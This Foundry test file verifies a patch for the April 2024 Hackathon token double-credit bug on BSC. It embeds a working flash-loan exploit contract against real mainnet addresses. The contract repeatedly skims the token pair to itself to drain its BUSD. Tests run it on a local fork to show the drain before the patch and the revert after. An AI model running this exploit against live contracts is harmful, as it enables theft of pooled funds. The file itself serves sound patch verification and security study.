// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Hackathon token (BSC, April 2024) double-credit bug.
//
// The fix (patch/fix.diff): in Hackathon._transfer() the SELL branch becomes
// `else if (pair[recipient])`, so a transfer is a BUY or a SELL, never both. A
// pair-to-pair self-transfer (PancakePair.skim(pair)) then credits the pair once, minus
// the buy fee, instead of twice. The patched runtime in
// patch/runtime/0x11cee747faaf0c0801075253ac28ab503c888888.hex is the patched source
// (patch/src/Hackathon.sol) compiled with the on-chain settings (v0.5.16, optimizer 200);
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-04-Hackathon_exp --match-path test/Hackathon_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IPairLike {
    function skim(address to) external;
    function sync() external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IRouterLike {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IDPPLike {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

IPairLike constant PAIR = IPairLike(0xd46f4a4B57D8EC355fe83F9AE75d4cC04DE371ED);
IRouterLike constant ROUTER = IRouterLike(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IDPPLike constant DPP = IDPPLike(0x6098A5638d8D7e9Ed2f952d35B2b67c34EC6B476);
IERC20Like constant BUSD = IERC20Like(0x55d398326f99059fF775485246999027B3197955);
IERC20Like constant HACKATHON = IERC20Like(0x11cee747Faaf0C0801075253ac28aB503C888888);

/// The DeFiHackLabs attack from test/Hackathon_exp.sol (testExploit + DPPFlashLoanCall),
/// moved into its own contract so it can run against both versions. Logic and constants
/// are unchanged.
contract HackathonAttacker {
    function run() external {
        DPP.flashLoan(0, 200_000 ether, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256 quoteAmount, bytes calldata) external {
        BUSD.approve(address(PAIR), type(uint256).max);
        BUSD.approve(address(ROUTER), type(uint256).max);
        uint256 j = 0;
        while (j < 10) {
            uint256 i = 0;
            swap_token_to_token(address(BUSD), address(HACKATHON), 200_000 * 1e18);
            HACKATHON.transfer(address(PAIR), HACKATHON.balanceOf(address(this)));
            while (i < 10) {
                PAIR.skim(address(PAIR));
                PAIR.skim(address(this));
                i++;
            }
            swap_token_to_token(address(HACKATHON), address(BUSD), HACKATHON.balanceOf(address(this)));
            j++;
        }
        BUSD.transfer(address(msg.sender), quoteAmount);
    }

    function swap_token_to_token(address a, address b, uint256 amount) internal {
        IERC20Like(a).approve(address(ROUTER), amount);
        address[] memory path = new address[](2);
        path[0] = a;
        path[1] = b;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}

contract HackathonPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x11cee747faaf0c0801075253ac28ab503c888888.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 37_854_043);
        vm.label(address(PAIR), "Hackathon/BUSD pair");
        vm.label(address(HACKATHON), "Hackathon");
        vm.label(address(BUSD), "BUSD");
        vm.label(address(DPP), "DODO DPP");
    }

    function _applyPatch() internal {
        vm.etch(address(HACKATHON), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched token lets the attack drain the pair's BUSD.
    function test_vulnerable_exploitDrainsPairBusd() public {
        uint256 pairBusdBefore = BUSD.balanceOf(address(PAIR));
        HackathonAttacker attacker = new HackathonAttacker();
        attacker.run();
        uint256 profit = BUSD.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker BUSD profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair BUSD lost", pairBusdBefore - BUSD.balanceOf(address(PAIR)), 18);
        assertGt(profit, 20_000 ether, "vulnerable token should let the attacker take > 20k BUSD");
    }

    /// The patched token: the same attack reverts and the pair keeps all its BUSD.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairBusdBefore = BUSD.balanceOf(address(PAIR));
        uint256 pairHackBefore = HACKATHON.balanceOf(address(PAIR));
        uint256 dppBusdBefore = BUSD.balanceOf(address(DPP));
        HackathonAttacker attacker = new HackathonAttacker();

        vm.expectRevert(bytes("TransferHelper: TRANSFER_FROM_FAILED"));
        attacker.run();

        emit log_named_decimal_uint("patched: pair BUSD before", pairBusdBefore, 18);
        emit log_named_decimal_uint("patched: pair BUSD after", BUSD.balanceOf(address(PAIR)), 18);
        assertEq(BUSD.balanceOf(address(attacker)), 0, "attacker gets no BUSD");
        assertEq(BUSD.balanceOf(address(PAIR)), pairBusdBefore, "pair keeps its BUSD");
        assertEq(HACKATHON.balanceOf(address(PAIR)), pairHackBefore, "pair Hackathon unchanged");
        assertEq(BUSD.balanceOf(address(DPP)), dppBusdBefore, "flash-loan pool unchanged");
    }

    /// The root cause directly: a pair self-transfer (skim(pair)) can no longer grow the
    /// pair's balance. It is taxed once as a BUY, so the pair ends lower, not higher.
    function test_patched_selfSkimDoesNotMint() public {
        _applyPatch();
        address user = makeAddr("user");
        deal(address(BUSD), user, 1_000 ether);
        _swap(user, address(BUSD), address(HACKATHON), 1_000 ether);
        uint256 donated = HACKATHON.balanceOf(user);
        vm.prank(user);
        HACKATHON.transfer(address(PAIR), donated);

        uint256 supplyBefore = HACKATHON.totalSupply();
        uint256 pairBefore = HACKATHON.balanceOf(address(PAIR));
        uint256 deadBefore = HACKATHON.balanceOf(address(0xdEaD));
        PAIR.skim(address(PAIR));
        uint256 pairAfter = HACKATHON.balanceOf(address(PAIR));
        uint256 deadAfter = HACKATHON.balanceOf(address(0xdEaD));

        emit log_named_decimal_uint("patched: pair Hackathon before skim(pair)", pairBefore, 18);
        emit log_named_decimal_uint("patched: pair Hackathon after skim(pair)", pairAfter, 18);
        assertLe(pairAfter, pairBefore, "self-skim must not inflate the pair");
        // Conservation: what left the pair went to the dead address as the buy fee.
        assertEq(pairBefore - pairAfter, deadAfter - deadBefore, "pair loss == fee to dead");
        assertEq(HACKATHON.totalSupply(), supplyBefore, "no supply change");
    }

    /// Honest trading still works on the patched token: buy, then sell, through the router.
    function test_patched_buyAndSellStillWork() public {
        _applyPatch();
        address user = makeAddr("trader");
        deal(address(BUSD), user, 1_000 ether);

        uint256 deadBefore = HACKATHON.balanceOf(address(0xdEaD));
        _swap(user, address(BUSD), address(HACKATHON), 1_000 ether);
        uint256 bought = HACKATHON.balanceOf(user);
        assertGt(bought, 0, "buy delivers Hackathon");
        assertGt(HACKATHON.balanceOf(address(0xdEaD)), deadBefore, "buy fee charged");
        emit log_named_decimal_uint("patched: Hackathon bought for 1000 BUSD", bought, 18);

        uint256 pairHackBefore = HACKATHON.balanceOf(address(PAIR));
        _swap(user, address(HACKATHON), address(BUSD), bought);
        assertEq(HACKATHON.balanceOf(user), 0, "all Hackathon sold");
        // A SELL still credits the pair with the full amount (the sell branch is unchanged).
        assertEq(HACKATHON.balanceOf(address(PAIR)) - pairHackBefore, bought, "pair receives the sold tokens");
        uint256 busdBack = BUSD.balanceOf(user);
        emit log_named_decimal_uint("patched: BUSD back after selling", busdBack, 18);
        assertGt(busdBack, 800 ether, "round trip costs only fees and price impact");
        assertLt(busdBack, 1_000 ether, "no free BUSD");

        // A plain wallet-to-wallet transfer is unchanged.
        address friend = makeAddr("friend");
        deal(address(BUSD), user, 100 ether);
        _swap(user, address(BUSD), address(HACKATHON), 100 ether);
        uint256 bal = HACKATHON.balanceOf(user);
        vm.prank(user);
        HACKATHON.transfer(friend, bal);
        assertEq(HACKATHON.balanceOf(friend), bal, "plain transfer delivers the amount");
    }

    function _swap(address who, address a, address b, uint256 amount) internal {
        address[] memory path = new address[](2);
        path[0] = a;
        path[1] = b;
        vm.startPrank(who);
        IERC20Like(a).approve(address(ROUTER), amount);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, who, block.timestamp);
        vm.stopPrank();
    }
}
